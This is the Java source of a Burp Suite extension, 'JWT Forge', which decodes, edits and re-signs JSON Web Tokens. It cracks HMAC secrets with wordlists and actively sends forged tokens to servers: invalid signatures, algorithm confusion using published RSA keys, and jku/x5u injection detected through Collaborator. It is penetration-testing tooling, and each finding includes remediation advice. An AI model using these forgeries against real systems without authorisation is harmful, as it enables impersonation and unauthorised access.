package io.github.begdebekir.burp.jwtforge;

import burp.api.montoya.BurpExtension;
import burp.api.montoya.MontoyaApi;
import burp.api.montoya.http.Http;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.http.message.requests.HttpRequest;
import burp.api.montoya.scanner.AuditResult;
import burp.api.montoya.scanner.ConsolidationAction;
import burp.api.montoya.scanner.audit.insertionpoint.AuditInsertionPoint;
import burp.api.montoya.scanner.audit.issues.AuditIssue;
import burp.api.montoya.scanner.audit.issues.AuditIssueConfidence;
import burp.api.montoya.scanner.audit.issues.AuditIssueSeverity;
import burp.api.montoya.scanner.scancheck.ActiveScanCheck;
import burp.api.montoya.scanner.scancheck.PassiveScanCheck;
import burp.api.montoya.scanner.scancheck.ScanCheckType;
import burp.api.montoya.ui.Selection;
import burp.api.montoya.ui.contextmenu.ContextMenuEvent;
import burp.api.montoya.ui.contextmenu.ContextMenuItemsProvider;
import burp.api.montoya.ui.editor.extension.EditorCreationContext;
import burp.api.montoya.ui.editor.extension.EditorMode;
import burp.api.montoya.ui.editor.extension.ExtensionProvidedHttpRequestEditor;
import io.github.begdebekir.burp.common.Issues;
import io.github.begdebekir.burp.common.Net;
import io.github.begdebekir.burp.common.Similarity;
import io.github.begdebekir.burp.common.Text;
import io.github.begdebekir.burp.common.Ui;
import io.github.begdebekir.burp.common.Workers;

import javax.swing.*;
import java.awt.*;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;

/** JWT Forge — JWT editor tab, passive analysis, active attacks and secret cracking. */
public class JwtForgeExtension implements BurpExtension {
    static final String NAME = "JWT Forge";
    private static final String BG = "JSON Web Tokens are signed so the server can trust their claims. If the signature is not "
            + "verified correctly, an attacker can change claims such as the user id or role and impersonate any user.";

    private MontoyaApi api;
    private ExecutorService pool;
    private final Map<String, String> crackCache = new ConcurrentHashMap<>();

    @Override
    public void initialize(MontoyaApi api) {
        this.api = api;
        api.extension().setName(NAME);
        pool = Workers.pool(api, "jwtforge", 2);
        api.userInterface().registerHttpRequestEditorProvider(Editor::new);
        api.scanner().registerPassiveScanCheck(new Passive(), ScanCheckType.PER_REQUEST);
        api.scanner().registerActiveScanCheck(new Active(), ScanCheckType.PER_REQUEST);
        api.userInterface().registerContextMenuItemsProvider(new Menu());
        SwingUtilities.invokeLater(() -> {
            JPanel root = new JPanel(new BorderLayout());
            root.add(Ui.header("JWT Forge — token workbench",
                    "Paste a token to decode, edit, re-sign, crack or forge it. In Proxy/Repeater, open the <b>JWT Forge</b> tab of any request that carries a JWT."), BorderLayout.NORTH);
            root.add(new JwtPanel(api, false), BorderLayout.CENTER);
            Ui.themed(api, root);
            api.userInterface().registerSuiteTab(NAME, root);
        });
        api.logging().logToOutput(NAME + " loaded — editor tab, passive + active scan checks and context menu registered.");
    }

    // --------------------------------------------------------------- editor

    private final class Editor implements ExtensionProvidedHttpRequestEditor {
        private final JwtPanel panel;
        private final JComboBox<String> which = new JComboBox<>();
        {
            // token data from the request: shown literally, never as Swing HTML
            which.setRenderer(new DefaultListCellRenderer() {
                @Override
                public Component getListCellRendererComponent(JList<?> l, Object v, int i, boolean s, boolean f) {
                    putClientProperty("html.disable", Boolean.TRUE);
                    super.getListCellRendererComponent(l, v, i, s, f);
                    return this;
                }
            });
        }
        private final JPanel root = new JPanel(new BorderLayout());
        private HttpRequestResponse current;
        private List<Jwt> tokens = new ArrayList<>();
        private boolean loading;

        Editor(EditorCreationContext ctx) {
            panel = new JwtPanel(api, ctx.editorMode() != EditorMode.READ_ONLY);
            which.addActionListener(e -> {
                if (!loading && which.getSelectedIndex() >= 0 && which.getSelectedIndex() < tokens.size()) {
                    panel.load(tokens.get(which.getSelectedIndex()).raw);
                }
            });
            root.add(Ui.row(new JLabel("Token:"), which), BorderLayout.NORTH);
            root.add(panel, BorderLayout.CENTER);
            Ui.themed(api, root);
        }

        @Override
        public HttpRequest getRequest() {
            if (current == null) return null;
            HttpRequest req = current.request();
            int i = which.getSelectedIndex();
            if (!panel.isModified() || i < 0 || i >= tokens.size()) return req;
            return replaceToken(req, tokens.get(i).raw, panel.token());
        }

        @Override
        public void setRequestResponse(HttpRequestResponse rr) {
            current = rr;
            tokens = Jwt.findAll(rr.request().toString());
            loading = true;
            which.removeAllItems();
            for (Jwt j : tokens) which.addItem(j.alg() + "  " + Text.truncate(j.raw, 60) + "  " + where(rr.request(), j.raw));
            loading = false;
            if (!tokens.isEmpty()) {
                which.setSelectedIndex(0);
                panel.load(tokens.get(0).raw);
            }
        }

        @Override
        public boolean isEnabledFor(HttpRequestResponse rr) {
            return rr.request() != null && Jwt.PATTERN.matcher(rr.request().toString()).find()
                    && !Jwt.findAll(rr.request().toString()).isEmpty();
        }

        @Override public String caption() { return NAME; }
        @Override public Component uiComponent() { return root; }
        @Override public Selection selectedData() { return null; }
        @Override public boolean isModified() { return panel.isModified(); }
    }

    static String where(HttpRequest req, String token) {
        int idx = req.toString().indexOf(token);
        if (idx < 0) return "";
        if (idx >= req.bodyOffset()) return "(body)";
        String headers = req.toString().substring(0, idx);
        int ls = headers.lastIndexOf('\n');
        String line = headers.substring(ls + 1);
        int c = line.indexOf(':');
        return c > 0 ? "(" + line.substring(0, c) + ")" : "(request line)";
    }

    /** Replace a token everywhere, fixing Content-Length when it is in the body. */
    static HttpRequest replaceToken(HttpRequest req, String oldToken, String newToken) {
        String raw = req.toString();
        int off = req.bodyOffset();
        String head = raw.substring(0, Math.min(off, raw.length())).replace(oldToken, newToken);
        String body = req.bodyToString();
        HttpRequest out = HttpRequest.httpRequest(req.httpService(), head);
        return body.isEmpty() ? out : out.withBody(body.replace(oldToken, newToken));
    }

    // -------------------------------------------------------------- passive

    private final class Passive implements PassiveScanCheck {
        @Override public String checkName() { return "JWT Forge passive"; }

        @Override
        public AuditResult doCheck(HttpRequestResponse rr) {
            List<AuditIssue> issues = new ArrayList<>();
            HttpRequest req = rr.request();
            for (Jwt j : Jwt.findAll(req.toString())) {
                String alg = j.alg();
                HttpRequestResponse ev = Issues.markRequest(rr, j.raw);
                if (alg.equalsIgnoreCase("none")) {
                    issues.add(Issues.issue("JWT uses alg=none", "The request carries an unsigned JWT (" + Issues.code("alg: " + alg) + ").",
                            "Reject tokens whose alg is 'none'; pin the expected algorithm on the server.", BG, rr,
                            AuditIssueSeverity.HIGH, AuditIssueConfidence.FIRM, ev));
                }
                if (alg.toUpperCase().startsWith("HS")) {
                    String secret = crackCache.computeIfAbsent(j.signingInput() + j.signatureB64,
                            k -> {
                                String s = j.crack(Jwt.WEAK_SECRETS);
                                if (s == null) s = j.crack(j.contextSecrets(Net.hostOf(req)));
                                return s == null ? "\u0000none" : s;
                            });
                    if (!secret.equals("\u0000none")) {
                        issues.add(Issues.issue("JWT signed with a weak secret",
                                "The " + Text.html(alg) + " signature of this JWT verifies with the secret "
                                        + Issues.code(secret.isEmpty() ? "(empty string)" : secret)
                                        + ". Anyone can forge valid tokens with arbitrary claims. Use the JWT Forge tab → Sign to create one.",
                                "Use a long, random secret (at least 256 bits) kept outside the source code, or switch to an asymmetric algorithm.",
                                BG, rr, AuditIssueSeverity.HIGH, AuditIssueConfidence.CERTAIN, ev));
                    }
                }
                Map<String, Object> p = j.payload();
                if (!p.containsKey("exp")) {
                    issues.add(Issues.issue("JWT without expiration", "The JWT has no " + Issues.code("exp") + " claim, so a stolen token stays valid forever.",
                            "Issue short-lived tokens with an exp claim and validate it.", BG, rr,
                            AuditIssueSeverity.LOW, AuditIssueConfidence.CERTAIN, ev));
                } else if (p.get("exp") instanceof Number exp && p.get("iat") instanceof Number iat
                        && exp.longValue() - iat.longValue() > 30L * 24 * 3600) {
                    issues.add(Issues.issue("JWT with a very long lifetime",
                            "The token is valid for " + ((exp.longValue() - iat.longValue()) / 86400) + " days (exp - iat).",
                            "Keep access tokens short-lived (minutes to hours) and use refresh tokens.", BG, rr,
                            AuditIssueSeverity.INFORMATION, AuditIssueConfidence.CERTAIN, ev));
                }
                List<String> sensitive = new ArrayList<>();
                for (String k : p.keySet()) {
                    if (k.toLowerCase().matches(".*(pass(word)?|pwd|secret|ssn|credit|card|cvv|iban|private).*")) sensitive.add(k);
                }
                if (!sensitive.isEmpty()) {
                    issues.add(Issues.issue("Sensitive data in JWT payload",
                            "JWT payloads are only base64-encoded, not encrypted. Claims that look sensitive: " + Issues.code(String.join(", ", sensitive)),
                            "Do not store secrets or personal data in JWT claims; use opaque references instead.", BG, rr,
                            AuditIssueSeverity.LOW, AuditIssueConfidence.TENTATIVE, ev));
                }
                String q = req.query();
                if (q != null && q.contains(j.raw)) {
                    issues.add(Issues.issue("JWT transmitted in URL",
                            "The token is sent in the query string, where it is stored in logs, browser history and Referer headers.",
                            "Send tokens in the Authorization header or a secure cookie.", BG, rr,
                            AuditIssueSeverity.LOW, AuditIssueConfidence.CERTAIN, ev));
                }
            }
            return AuditResult.auditResult(issues);
        }

        @Override
        public ConsolidationAction consolidateIssues(AuditIssue a, AuditIssue b) {
            return Issues.consolidate(a, b);
        }
    }

    // --------------------------------------------------------------- active

    private final class Active implements ActiveScanCheck {
        @Override public String checkName() { return "JWT Forge active"; }

        @Override
        public AuditResult doCheck(HttpRequestResponse base, AuditInsertionPoint ip, Http http) {
            List<AuditIssue> issues = new ArrayList<>();
            HttpRequest req = base.request();
            List<Jwt> tokens = Jwt.findAll(req.toString());
            if (tokens.isEmpty()) return AuditResult.auditResult(issues);
            Jwt j = tokens.get(0);
            if (j.alg().equalsIgnoreCase("none")) return AuditResult.auditResult(issues);

            HttpRequestResponse baseline = Net.ok(base) ? base : Net.send(http, req);
            HttpRequestResponse again = Net.send(http, req);
            if (baseline == null || again == null) return AuditResult.auditResult(issues);
            // Unstable endpoint: comparisons would be meaningless.
            if (!Similarity.samePage(Net.status(baseline), Net.body(baseline), Net.status(again), Net.body(again), 0.9)) {
                return AuditResult.auditResult(issues);
            }
            HttpRequestResponse control = Net.send(http, replaceToken(req, j.raw, j.invalidSignature()));
            if (control == null) return AuditResult.auditResult(issues);

            if (accepted(baseline, control)) {
                issues.add(Issues.issue("JWT signature not verified",
                        "The token's signature was replaced with garbage and the server returned the same response as for the valid token. "
                                + "The signature is not checked at all, so every claim can be forged.",
                        "Verify the signature of every JWT with a trusted key and a pinned algorithm before using any claim.",
                        BG, base, AuditIssueSeverity.HIGH, AuditIssueConfidence.FIRM,
                        baseline, Issues.markRequest(control, j.invalidSignature())));
                return AuditResult.auditResult(issues);
            }
            for (Jwt.Attack a : j.automaticAttacks()) {
                HttpRequestResponse rr = Net.send(http, replaceToken(req, j.raw, a.token()));
                if (rr != null && accepted(baseline, rr)) {
                    issues.add(Issues.issue("JWT forgery accepted: " + a.name(),
                            "A forged token was accepted (same response as the valid token, while a token with a broken signature was rejected).<br><br>"
                                    + "<b>Attack:</b> " + Text.html(a.description()) + "<br><b>Forged token:</b> " + Issues.code(a.token()),
                            "Pin the expected algorithm and key on the server; ignore alg/kid/jwk/jku values supplied in the token header.",
                            BG, base, AuditIssueSeverity.HIGH, AuditIssueConfidence.FIRM,
                            baseline, Issues.markRequest(control, j.invalidSignature()), Issues.markRequest(rr, a.token())));
                }
            }
            issues.addAll(keyUrlFetch(base, req, j, http, baseline, control));
            // Algorithm confusion with the server's own published key: RS/PS tokens only, keys found automatically.
            String alg = j.alg().toUpperCase();
            if (alg.startsWith("RS") || alg.startsWith("PS")) {
                for (Map.Entry<String, String> key : publishedKeys(req, http).entrySet()) {
                    for (Jwt.Attack a : j.keyConfusion(key.getValue())) {
                        HttpRequestResponse rr = Net.send(http, replaceToken(req, j.raw, a.token()));
                        if (rr == null || !accepted(baseline, rr)) continue;
                        issues.add(Issues.issue("JWT algorithm confusion (RS→HS256) with the published key",
                                "The server's RSA public key was downloaded from " + Issues.code(key.getKey()) + " and used as an <b>HMAC secret</b> to sign an "
                                        + "HS256 token. The server accepted it (same response as the valid token, while a broken signature was rejected): "
                                        + "it lets the token choose the algorithm, so <b>anyone can forge tokens with the public key</b>.<br><br>"
                                        + "<b>Variant:</b> " + Text.html(a.name()) + "<br><b>Forged token:</b> " + Issues.code(a.token()),
                                "Pin the algorithm per key on the server (RS256 keys are never used for HMAC) and ignore the token's alg header.",
                                BG, base, AuditIssueSeverity.HIGH, AuditIssueConfidence.CERTAIN,
                                baseline, Issues.markRequest(control, j.invalidSignature()), Issues.markRequest(rr, a.token())));
                        return AuditResult.auditResult(issues);
                    }
                }
            }
            return AuditResult.auditResult(issues);
        }

        private boolean accepted(HttpRequestResponse baseline, HttpRequestResponse test) {
            return Similarity.samePage(Net.status(baseline), Net.body(baseline), Net.status(test), Net.body(test), 0.92);
        }

        @Override
        public ConsolidationAction consolidateIssues(AuditIssue a, AuditIssue b) {
            return Issues.consolidate(a, b);
        }
    }

    private volatile burp.api.montoya.collaborator.CollaboratorClient collab;
    private volatile boolean collabTried;
    private final java.util.Set<String> keyUrlTested = ConcurrentHashMap.newKeySet();

    private burp.api.montoya.collaborator.CollaboratorClient collab() {
        if (!collabTried) {
            collabTried = true;
            try {
                collab = api.collaborator().createClient();
            } catch (Exception e) {
                api.logging().logToOutput("JWT Forge: Burp Collaborator not available (" + e.getMessage() + "); jku/x5u fetch test disabled.");
            }
        }
        return collab;
    }

    /**
     * jku / x5u injection, detected out-of-band: each header points at a fresh Collaborator URL. A server that downloads keys
     * from a URL named in the token can be fed the attacker's own key set — every claim becomes forgeable. Once per endpoint.
     */
    List<AuditIssue> keyUrlFetch(HttpRequestResponse base, HttpRequest req, Jwt j, Http http, HttpRequestResponse baseline, HttpRequestResponse control) {
        List<AuditIssue> issues = new ArrayList<>();
        var client = collab();
        if (client == null || !keyUrlTested.add(req.method() + " " + Net.origin(req) + req.pathWithoutQuery())) return issues;
        Map<String, Object[]> sent = new java.util.LinkedHashMap<>();
        for (String header : new String[]{"jku", "x5u"}) {
            String host;
            try {
                host = client.generatePayload().toString();
            } catch (Exception e) {
                return issues;
            }
            Jwt.Attack a = j.jku("https://" + host + "/.well-known/jwks.json", header);
            HttpRequestResponse rr = Net.send(http, replaceToken(req, j.raw, a.token()));
            if (rr != null) sent.put(host, new Object[]{header, a, rr});
        }
        Map<String, burp.api.montoya.collaborator.InteractionType> seen = new java.util.LinkedHashMap<>();
        for (int attempt = 0; attempt < 3 && seen.size() < sent.size(); attempt++) {
            Workers.sleep(1500);
            for (String host : sent.keySet()) {
                try {
                    for (var i : client.getInteractions(burp.api.montoya.collaborator.InteractionFilter.interactionPayloadFilter(host)))
                        if (i.type() == burp.api.montoya.collaborator.InteractionType.HTTP || !seen.containsKey(host)) seen.put(host, i.type());
                } catch (Exception ignored) {
                    // keep polling the other payload
                }
            }
        }
        for (Map.Entry<String, Object[]> e : sent.entrySet()) {
            var type = seen.get(e.getKey());
            if (type == null) continue;
            String header = (String) e.getValue()[0];
            Jwt.Attack a = (Jwt.Attack) e.getValue()[1];
            HttpRequestResponse rr = (HttpRequestResponse) e.getValue()[2];
            boolean httpFetch = type == burp.api.montoya.collaborator.InteractionType.HTTP;
            boolean accepted = accepted(baseline, rr) && !accepted(baseline, control);
            issues.add(Issues.issue("JWT " + header + " header URL " + (httpFetch ? "fetched" : "resolved") + " by the server",
                    "The token's " + Issues.code(header) + " header was set to " + Issues.code("https://" + e.getKey() + "/.well-known/jwks.json")
                            + " and the server made a <b>" + type.name() + "</b> interaction with that host. "
                            + (httpFetch ? "It downloads verification keys from a URL chosen by the token: host a JWKS with your own RSA key there "
                            + "(JWT Forge → <i>jku / x5u</i> tool) and sign any claims you like. The same flaw is also a blind SSRF."
                            : "Only DNS was observed; the download may be blocked by egress filtering.")
                            + (accepted ? "<br><br>The forged token was even accepted as-is." : "")
                            + "<br><br><b>Forged token:</b> " + Issues.code(a.token()),
                    "Never fetch keys from URLs in the token. Use a fixed, server-side JWKS URL (or an allow-list) and pin the algorithm.",
                    BG, base, httpFetch ? AuditIssueSeverity.HIGH : AuditIssueSeverity.MEDIUM,
                    httpFetch ? AuditIssueConfidence.FIRM : AuditIssueConfidence.TENTATIVE,
                    baseline, Issues.markRequest(rr, a.token())));
        }
        return issues;
    }

    private static boolean accepted(HttpRequestResponse baseline, HttpRequestResponse test) {
        return Similarity.samePage(Net.status(baseline), Net.body(baseline), Net.status(test), Net.body(test), 0.92);
    }

    private final Map<String, Map<String, String>> keysByOrigin = new ConcurrentHashMap<>();

    /** RSA public keys the server publishes (JWKS, OIDC metadata → jwks_uri), as PEM keyed by source URL. Cached per origin. */
    Map<String, String> publishedKeys(HttpRequest req, Http http) {
        String origin = Net.origin(req);
        return keysByOrigin.computeIfAbsent(origin, o -> {
            Map<String, String> found = new java.util.LinkedHashMap<>();
            for (String path : Jwt.JWKS_PATHS) {
                HttpRequest get = Net.removeHeaderAll(req.withMethod("GET").withPath(path).withBody(""), "Content-Type");
                HttpRequestResponse rr = Net.send(http, get);
                if (rr == null || Net.status(rr) != 200) continue;
                String body = Net.body(rr);
                String uri = Jwt.jwksUri(body);
                if (uri != null) {
                    try {
                        HttpRequestResponse k = Net.send(http, HttpRequest.httpRequestFromUrl(uri));
                        if (k != null) for (String pem : Jwt.pemsFromJwks(Net.body(k))) found.putIfAbsent(uri + " #" + found.size(), pem);
                    } catch (Exception ignored) {
                        // bad URL
                    }
                }
                for (String pem : Jwt.pemsFromJwks(body)) found.putIfAbsent(o + path + " #" + found.size(), pem);
                if (found.size() >= 4) break;
            }
            if (!found.isEmpty()) api.logging().logToOutput("JWT Forge: " + found.size() + " published RSA key(s) found on " + o + " " + found.keySet());
            return found;
        });
    }

    // ---------------------------------------------------------- context menu

    private final class Menu implements ContextMenuItemsProvider {
        @Override
        public List<Component> provideMenuItems(ContextMenuEvent event) {
            List<HttpRequestResponse> sel = new ArrayList<>(event.selectedRequestResponses());
            event.messageEditorRequestResponse().ifPresent(m -> sel.add(m.requestResponse()));
            List<Jwt> tokens = new ArrayList<>();
            for (HttpRequestResponse rr : sel) {
                tokens.addAll(Jwt.findAll(rr.request().toString()));
                if (rr.response() != null) tokens.addAll(Jwt.findAll(rr.response().toString()));
            }
            if (tokens.isEmpty()) return List.of();
            JMenuItem crack = new JMenuItem("JWT Forge: crack HMAC secret with wordlist…");
            crack.addActionListener(e -> {
                List<String> words = Ui.loadWordlist(Ui.frame(api));
                if (words == null) return;
                Workers.run(api, pool, () -> {
                    StringBuilder sb = new StringBuilder();
                    long t0 = System.currentTimeMillis();
                    for (Jwt j : tokens) {
                        if (!j.alg().toUpperCase().startsWith("HS")) continue;
                        String s = j.crack(words);
                        if (s == null) s = j.crack(j.contextSecrets(sel.isEmpty() ? null : Net.hostOf(sel.get(0).request())));
                        sb.append(Text.truncate(j.raw, 40)).append(" → ")
                                .append(s == null ? "not found" : "SECRET = '" + s + "'").append('\n');
                    }
                    String msg = sb.length() == 0 ? "No HS256/384/512 tokens in the selection." : sb.toString();
                    api.logging().logToOutput("JWT Forge crack (" + words.size() + " words, "
                            + (System.currentTimeMillis() - t0) + " ms):\n" + msg);
                    Ui.later(() -> JOptionPane.showMessageDialog(Ui.frame(api), msg, "JWT Forge — " + words.size() + " candidates", JOptionPane.INFORMATION_MESSAGE));
                });
            });
            JMenuItem decode = new JMenuItem("JWT Forge: show decoded claims");
            decode.addActionListener(e -> {
                StringBuilder sb = new StringBuilder();
                for (Jwt j : tokens) {
                    sb.append(j.headerJson).append('\n').append(j.payloadJson).append('\n');
                    Object exp = j.payload().get("exp");
                    if (exp instanceof Number n) sb.append("exp = ").append(Instant.ofEpochSecond(n.longValue())).append('\n');
                    sb.append('\n');
                }
                JTextArea a = new JTextArea(sb.toString(), 15, 70);
                a.setFont(Ui.mono(api));
                JOptionPane.showMessageDialog(Ui.frame(api), new JScrollPane(a), "JWT Forge — decoded", JOptionPane.PLAIN_MESSAGE);
            });
            JMenuItem attack = new JMenuItem("JWT Forge: attack this request (all forgeries + published-key confusion)");
            attack.addActionListener(e -> sel.forEach(rr -> Workers.run(api, pool, () -> {
                List<AuditIssue> found = new Active().doCheck(rr, null, api.http()).auditIssues();
                for (AuditIssue i : found) {
                    try {
                        api.siteMap().add(i);
                    } catch (Exception ignored) {
                        // Community edition
                    }
                }
                StringBuilder sb = new StringBuilder();
                for (AuditIssue i : found) sb.append("• ").append(i.name()).append('\n');
                String msg = found.isEmpty() ? "No forgery was accepted for " + rr.request().url() : sb.toString();
                api.logging().logToOutput("JWT Forge attack on " + rr.request().url() + ":\n" + msg);
                Ui.later(() -> JOptionPane.showMessageDialog(Ui.frame(api), msg, "JWT Forge — attack results", JOptionPane.INFORMATION_MESSAGE));
            })));
            return List.of(attack, crack, decode);
        }
    }
}
